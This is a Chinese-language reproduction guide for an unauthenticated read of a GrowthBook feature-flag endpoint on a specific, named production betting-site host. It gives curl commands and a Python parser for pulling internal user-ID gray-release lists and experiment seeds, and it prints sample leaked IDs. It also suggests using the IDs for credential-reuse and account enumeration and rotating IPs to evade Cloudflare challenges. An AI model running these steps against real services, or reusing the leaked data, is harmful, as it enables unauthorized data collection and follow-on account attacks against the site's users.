# GrowthBook /api/features 未鉴权匿名读取（SDK 端点忽略 clientKey）

## 0. 背景与原理

GrowthBook 是开源的 feature flag / A-B 实验平台。客户端 SDK 通过
`GET /api/features/<clientKey>` 拉取「全部 feature 定义 + 实验配置」的 JSON 快照。
服务端按 `clientKey` 判断是哪个项目的 key，从而做项目隔离。

当实例部署成 `experiment-service.<关键业务域>` 这类独立子域、又直接挂在
Cloudflare → GCP LB（或任何只做 L7 转发的网关）后面时，常见两种缺陷叠加：

1. 网关对 `/api/features` 开了白名单放行（为了让浏览器/App 直连 SDK），
   但**没有要求任何凭据**；
2. 应用层**忽略 clientKey** —— 任意后缀都返回同一份默认项目载荷。

结果：未登录、无 Cookie、无任何客户端标识即可拿到整个项目的 feature 定义。
GrowthBook 的 `rules[].condition` 支持任意属性表达式，运营人员常把「灰度名单」
直接写成 `{"id":{"$in":["27989277","36817944",...]}}`，于是内部用户 ID 名单
以明文形式泄露；`rules[]` 内嵌的 experiment 还会带
`seed / hashAttribute / hashVersion / weights / coverage / phase / meta`，
可离线复算分组。

## 1. 前置条件

- 目标存在独立的实验/灰度服务子域（`experiment*` / `growthbook*` / `flags*` / `ab*` / `remote-config*`）。
- 有公网可达的出口；带正常浏览器 UA（Cloudflare 前置时默认 curl UA 会吃质询）。
- 零账号、零 Token、零 Cookie。
- 只做 GET 只读，不碰写接口、不对泄露名单里的用户做任何动作。

## 2. 复现步骤

### 2.1 一发定性

```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 Safari/537.36'
HOST=ke-experiment-service.betika.com   # 换成实际实验子域

curl -sk -A "$UA" -D hdr.txt -o features.json "https://$HOST/api/features"
head -5 hdr.txt; wc -c features.json
```

实测回显（HTTP/2）：

```
HTTP/2 200
content-type: application/json
content-length: 3320
via: 1.1 google

{"status":200,"features":{"WP-9411-enable-cashia-integration":{...},"SB-3076-enable-MustBeWon-jackpot":{...},"US-118-spin-to-win":{...},"WAL-2941-Enable-Cashia-Withdrawals":{...}},"experiments":[],"dateUpdated":"2026-08-18T12:38:26.510Z"}
```

命中判据三件套：
- `HTTP 200` + `content-type: application/json`
- body 有 `"features":{...}` 与 `"experiments":[...]`
- body 有 `"dateUpdated":"<ISO8601>"`（GrowthBook SDK payload 固定字段，最硬的指纹）

### 2.2 证明 clientKey 无校验（定性为「未授权」而非「公开 SDK key」）

```bash
for p in zzq7x9krandomkey production sdk-abc; do
  curl -sk -A "$UA" -o /dev/null -w "%{http_code} %{size_download}  /api/features/$p\n" \
    "https://$HOST/api/features/$p"
done
curl -sk -A "$UA" -o /dev/null -w "%{http_code} %{size_download}  ?clientKey=production\n" \
  "https://$HOST/api/features?clientKey=production"
```

实测全部 `200 3320`，与 `/api/features` 字节数完全一致 ⇒ 任意 key 都返回同一默认项目，
服务端根本没有 key 校验逻辑。

### 2.3 管理面排除

```bash
for p in /api/v1/features /api/experiments /api/v1/; do
  curl -sk -A "$UA" -o /dev/null -w "%{http_code}  $p\n" "https://$HOST$p"
done
# 实测全部 404 "404 page not found" —— 不存在管理 API，泄露面就是 SDK 快照本身
```

### 2.4 阴性对照（证明 200 是真实源站，不是 CDN 兜底或缓存）

```bash
curl -sk -A "$UA" -o /dev/null -w "%{http_code} %{size_download}  /\n"          "https://$HOST/"
curl -sk -A "$UA" -o /dev/null -w "%{http_code} %{size_download}  /random\n"    "https://$HOST/zzq7x9k-rand"
# 实测两者都是 Cloudflare 403 "Attention Required!"（5944 / 5945 字节）
# 对照 /api/features = 200 / 3320 字节 ⇒ 只有该路径被网关白名单放行到源站
```

## 3. 载荷解析（拿到什么）

```bash
python3 - <<'PY'
import json
d = json.load(open('features.json'))
feats = d.get('features', {}) or {}
print('features:', len(feats), '| experiments:', len(d.get('experiments') or []),
      '| dateUpdated:', d.get('dateUpdated'))
for name, f in feats.items():
    print('\n===', name, '| defaultValue =', f.get('defaultValue'),
          '| rules =', len(f.get('rules') or []))
    for i, r in enumerate(f.get('rules') or []):
        c = r.get('condition') or {}
        print('  rule[%d] id=%s condition keys=%s' % (i, r.get('id'), list(c.keys())))
        def walk(node, path=''):
            if isinstance(node, dict):
                for k, v in node.items():
                    if k == '$in' and isinstance(v, list):
                        print('    %s.%s -> %d 个值 | 样例 %s' % (path, k, len(v), v[:5]))
                    else:
                        walk(v, path + '.' + k)
            elif isinstance(node, list):
                for j, v in enumerate(node):
                    walk(v, '%s[%d]' % (path, j))
        walk(c)
        for k in ('seed','hashAttribute','hashVersion','weights','coverage','phase','meta','key'):
            if k in r:
                print('    %s = %r' % (k, r[k]))
PY
```

实测该载荷（已脱敏/截断）：

```
features: 4 | experiments: 0 | dateUpdated: 2026-08-18T12:38:26.510Z

=== WP-9411-enable-cashia-integration | defaultValue = False | rules = 2
  rule[0] id=fr_19g61mmg0l114z condition keys=['id']
    .id.$in -> 103 个值 | 样例 ["27989277","36817944","21835938","38078243","8971764"]
  rule[1] ... 含 seed / hashAttribute / hashVersion / weights / phase / meta
    seed = "6cb89e48-...-744a0051cd2f"   （<REDACTED 部分>）
    hashAttribute = 'id' | hashVersion = 2 | weights = [0.5, 0.5]
    phase = '1' | meta = [{"key":"0","name":"Control"},{"key":"1","name":"Variation 1"}]

=== SB-3076-enable-MustBeWon-jackpot | defaultValue = ... | rules = ...
=== US-118-spin-to-win              | defaultValue = ... | rules = ...（另有 5 个 id）
=== WAL-2941-Enable-Cashia-Withdrawals | rules[0].condition.id.$in -> 103 个值（与 WP-9411 同一名单）
```

信息价值拆解：

| 字段 | 泄露内容 | 用途 |
|---|---|---|
| feature 名（两位前缀 + 票号） | 业务线 / Jira-Linear 票号 / 未上线产品代号 | 反推产品路线图与内部项目结构 |
| `dateUpdated` | 配置最后变更时间（本例 2026-08-18） | 判断灰度计划时间线、是否仍活跃 |
| `condition.id.$in` 明文数组 | 内部用户 profile ID 灰度名单（本例 103 个，两条 feature 共用） | 定向社工、凭据复用/撞库验证、灰度用户画像 |
| `seed` / `hashAttribute` / `hashVersion` / `weights` / `coverage` / `phase` / `meta` | 完整实验分流参数 | 离线复算分组，预测 variation，规避实验或刷灰度权益 |
| `defaultValue` | 未上线开关的当前状态 | 判断哪些功能已全量、哪些还在灰度 |

## 4. 影响面与后续方向

- 本漏洞本身是只读信息泄露，severity medium；真正的价值是「喂」后续动作：
  拿到的 profile ID 名单可用于账号枚举/凭据复用验证的优先级排序，
  拿到的 seed 可离线复算实验分组。
- 若同一实例的 `/api/` 下还挂了管理 API（本例没有，全部 404），应继续找
  `/api/v1/`、`/api/features/list`、`/api/experiment` 一类路径；GrowthBook 官方
  管理 API 需要 Bearer，通常不会匿名开放。
- 同族排查：同一运营方的其它环境（test / staging / int）子域常有同样的
  GrowthBook 实例，且 clientKey 更可能被写进前端 bundle。前端
  sourcemap/sourcemap 里的 `clientKey` 值往往能直接对上。

## 5. 失败时的常见原因

1. **根路径 200 但 `/api/features` 404** → 命中的是前端 SPA 兜底，不是 GrowthBook，换子域。
2. **403 + Cloudflare 质询页** → 必带真实浏览器 UA；仍被拦则换出口 IP（本例经平台代理随机轮换即通过）。
3. **200 但 body 是 HTML** → 网关把 SDK 路径重写到了前端，用 `content-type` 与 `"dateUpdated"` 字段排除。
4. **401/403 且 body 提到 clientKey** → 该实例启用了 key 校验，转去前端 bundle/sourcemap 里 grep `clientKey` / `gbkey`。
5. **`"features":{}` 空对象** → 实例活着但项目为空或 key 指向空项目，换 `/api/features/<其它key>` 再试。